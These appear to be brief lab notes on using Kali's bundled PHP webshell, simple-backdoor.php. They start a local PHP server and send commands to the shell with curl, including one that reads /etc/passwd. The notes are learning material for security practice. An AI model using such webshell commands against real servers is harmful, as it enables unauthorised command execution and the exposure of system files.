# Webshells!

Kali comes with some basic webshells, but the basic one we used today was simple-backdoor.php, which can be found here:
```bash
/usr/share/webshells/php/
```

We simply tested out the webshell with a few commands (by first copying the above file to our current dir), first we launched a localhost php server in our current dir with the following:
```bash
php -S 127.0.0.1:8090 -t .

```

Then we accessed that IP and port in a browser and via curl to run commands with the following syntax:
```bash
curl 127.0.0.1:8090/simple-backdoor.php?cmd=[command in html format]
```

For example, in order to get /etc/passwd, we would run 
```bash
curl 127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd
```